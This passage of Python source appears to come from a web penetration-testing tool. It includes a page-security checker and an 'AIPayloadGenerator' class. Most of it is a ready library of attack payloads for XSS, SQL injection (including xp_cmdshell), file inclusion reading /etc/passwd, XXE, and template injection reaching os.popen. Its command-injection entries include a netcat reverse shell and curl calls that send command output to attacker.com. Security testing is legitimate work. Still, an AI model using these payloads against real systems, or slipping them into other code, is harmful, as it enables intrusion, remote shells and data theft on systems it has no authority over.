        """Analyze page for sensitive storage, missing CSRF, inline JS."""
        issues = []
        for storage_type, storage_data in [
            ('localStorage', page_info.get('local_storage', {})),
            ('sessionStorage', page_info.get('session_storage', {}))
        ]:
            for key, value in storage_data.items():
                if any(s in (key or '').lower() for s in ['password', 'token', 'secret', 'key']):
                    issues.append({
                        'type': 'sensitive_data_storage',
                        'severity': 'high',
                        'description': f'Sensitive data found in {storage_type}: {key}',
                        'location': storage_type
                    })
        for form in page_info.get('forms', []):
            has_csrf = any(
                'csrf' in (i.get('name') or '').lower() or 'token' in (i.get('name') or '').lower()
                for i in form.get('inputs', [])
            )
            if not has_csrf and (form.get('method') or 'GET').upper() == 'POST':
                issues.append({
                    'type': 'missing_csrf_protection',
                    'severity': 'medium',
                    'description': 'Form without CSRF protection detected',
                    'form_action': form.get('action', '')
                })
        inline_scripts = [s for s in page_info.get('scripts', []) if s.get('type') == 'inline']
        if inline_scripts:
            issues.append({
                'type': 'inline_javascript',
                'severity': 'low',
                'description': f'Found {len(inline_scripts)} inline JavaScript blocks',
                'count': len(inline_scripts)
            })
        return {
            'total_issues': len(issues),
            'issues': issues,
            'security_score': max(0, 100 - (len(issues) * 10))
        }

    def close_browser(self) -> None:
        """Close the browser instance."""
        if self.driver:
            try:
                self.driver.quit()
            except Exception:
                pass
            self.driver = None
            logger.info("BrowserAgent: browser closed")


# =============================================================================
# AIPayloadGenerator - Contextual payload generation
# =============================================================================

class AIPayloadGenerator:
    """AI-powered payload generation system with contextual intelligence."""

    def __init__(self) -> None:
        self.payload_templates: Dict[str, Dict[str, List[str]]] = {
            "xss": {
                "basic": [
                    "<script>alert('XSS')</script>",
                    "javascript:alert('XSS')",
                    "'><script>alert('XSS')</script>"
                ],
                "advanced": [
                    "<img src=x onerror=alert('XSS')>",
                    "<svg onload=alert('XSS')>",
                    "';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//",
                    "\"><script>alert('XSS')</script><!--",
                    "<iframe src=\"javascript:alert('XSS')\">",
                    "<body onload=alert('XSS')>"
                ],
                "bypass": [
                    "<ScRiPt>alert('XSS')</ScRiPt>",
                    "<script>alert(String.fromCharCode(88,83,83))</script>",
                    "<img src=\"javascript:alert('XSS')\">",
                    "<svg/onload=alert('XSS')>",
                    "javascript:alert('XSS')",
                    "<details ontoggle=alert('XSS')>"
                ]
            },
            "sqli": {
                "basic": ["' OR '1'='1", "' OR 1=1--", "admin'--", "' UNION SELECT NULL--"],
                "advanced": [
                    "' UNION SELECT 1,2,3,4,5--",
                    "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                    "' AND (SELECT SUBSTRING(@@version,1,10))='Microsoft'--",
                    "'; EXEC xp_cmdshell('whoami')--",
                    "' OR 1=1 LIMIT 1--",
                    "' AND 1=(SELECT COUNT(*) FROM tablenames)--"
                ],
                "time_based": [
                    "'; WAITFOR DELAY '00:00:05'--",
                    "' OR (SELECT SLEEP(5))--",
                    "'; SELECT pg_sleep(5)--",
                    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
                ]
            },
            "lfi": {
                "basic": [
                    "../../../etc/passwd",
                    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"
                ],
                "advanced": [
                    "....//....//....//etc/passwd",
                    "..%2F..%2F..%2Fetc%2Fpasswd",
                    "....\\\\....\\\\....\\\\windows\\\\system32\\\\drivers\\\\etc\\\\hosts",
                    "/var/log/apache2/access.log",
                    "/proc/self/environ",
                    "/etc/passwd%00"
                ]
            },
            "cmd_injection": {
                "basic": ["; whoami", "| whoami", "& whoami", "`whoami`"],
                "advanced": [
                    "; cat /etc/passwd",
                    "| nc -e /bin/bash attacker.com 4444",
                    "&& curl http://attacker.com/$(whoami)",
                    "`curl http://attacker.com/$(id)`"
                ]
            },
            "xxe": {
                "basic": [
                    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/">]><foo>&xxe;</foo>'
                ]
            },
            "ssti": {
                "basic": ["{{7*7}}", "${7*7}", "#{7*7}", "<%=7*7%>"],
                "advanced": [
                    "{{config}}",
                    "{{''.__class__.__mro__[2].__subclasses__()}}",
                    "{{request.application.__globals__.__builtins__.__import__('os').popen('whoami').read()}}"
                ]
            }
        }

    def generate_contextual_payload(self, target_info: Dict[str, Any]) -> Dict[str, Any]:
        """Generate contextual payloads based on target information (attack_type, complexity, technology)."""
        attack_type = target_info.get("attack_type", "xss")
        complexity = target_info.get("complexity", "basic")
        target_tech = (target_info.get("technology") or "").lower()
        payloads = self._get_payloads(attack_type, complexity)
        enhanced_payloads = self._enhance_with_context(payloads, target_tech)
        test_cases = self._generate_test_cases(enhanced_payloads, attack_type)
        return {
            "attack_type": attack_type,
            "complexity": complexity,
            "payload_count": len(enhanced_payloads),
            "payloads": enhanced_payloads,
            "test_cases": test_cases,
            "recommendations": self._get_recommendations(attack_type)
        }

    def _get_payloads(self, attack_type: str, complexity: str) -> List[str]:
        """Get payload list for attack type and complexity."""
        if attack_type in self.payload_templates:
            if complexity in self.payload_templates[attack_type]:
                return list(self.payload_templates[attack_type][complexity])
            return list(self.payload_templates[attack_type].get("basic", []))
        return ["<!-- No payloads available for this attack type -->"]

    def _enhance_with_context(self, payloads: List[str], tech_context: str) -> List[Dict[str, Any]]:
        """Enhance payloads with context (basic + url_encoded variants, risk_level)."""
        enhanced = []
        for payload in payloads:
            enhanced.append({
                "payload": payload,
                "context": "basic",
                "encoding": "none",
                "risk_level": self._assess_risk_level(payload)
            })
            url_encoded = payload.replace(" ", "%20").replace("<", "%3C").replace(">", "%3E")
            enhanced.append({
                "payload": url_encoded,
                "context": "url_encoded",
                "encoding": "url",
                "risk_level": self._assess_risk_level(payload)
            })
        return enhanced

    def _generate_test_cases(
        self,
        payloads: List[Dict[str, Any]],
        attack_type: str
    ) -> List[Dict[str, Any]]:
        """Generate test cases (id, payload, method, expected_behavior, risk_level)."""
        test_cases = []
        for i, payload_info in enumerate(payloads[:5]):
            test_cases.append({
                "id": f"test_{i+1}",
                "payload": payload_info["payload"],
                "method": "GET" if len(payload_info["payload"]) < 100 else "POST",
                "expected_behavior": self._get_expected_behavior(attack_type),
                "risk_level": payload_info["risk_level"]
            })
        return test_cases

    def _get_expected_behavior(self, attack_type: str) -> str:
        """Return expected behavior description for the attack type."""
        behaviors = {
            "xss": "JavaScript execution or popup alert",
            "sqli": "Database error or data extraction",
            "lfi": "File content disclosure",
            "cmd_injection": "Command execution on server",
            "ssti": "Template expression evaluation",
            "xxe": "XML external entity processing"
        }
        return behaviors.get(attack_type, "Unexpected application behavior")

    def _assess_risk_level(self, payload: str) -> str:
        """Assess risk level (HIGH/MEDIUM/LOW) from payload content."""
        high_risk_indicators = ["system", "exec", "eval", "cmd", "shell", "passwd", "etc"]
        medium_risk_indicators = ["script", "alert", "union", "select"]
        payload_lower = payload.lower()
        if any(indicator in payload_lower for indicator in high_risk_indicators):
            return "HIGH"
        if any(indicator in payload_lower for indicator in medium_risk_indicators):
            return "MEDIUM"
        return "LOW"

    def _get_recommendations(self, attack_type: str) -> List[str]:
        """Get testing recommendations for the attack type."""
        recommendations: Dict[str, List[str]] = {
            "xss": [
                "Test in different input fields and parameters",
                "Try both reflected and stored XSS scenarios",
                "Test with different browsers for compatibility"
            ],
            "sqli": [
                "Test different SQL injection techniques",
                "Try both error-based and blind injection",
                "Test various database-specific payloads"
            ],
            "lfi": [
                "Test various directory traversal depths",
                "Try different encoding techniques",
                "Test for log file inclusion"
            ],
            "cmd_injection": [
                "Test different command separators",
                "Try both direct and blind injection",
                "Test with various payloads for different OS"
            ],
            "xxe": [
                "Test with external entity resolution",
                "Try file and HTTP entity URIs",
                "Check for SSRF via entity URIs"
            ],
            "ssti": [
                "Identify template engine (Jinja2, Twig, etc.)",
                "Test expression evaluation (e.g. {{7*7}})",
                "Escalate to RCE only in authorized tests"
            ]
        }
        return recommendations.get(attack_type, ["Test thoroughly", "Monitor responses"])
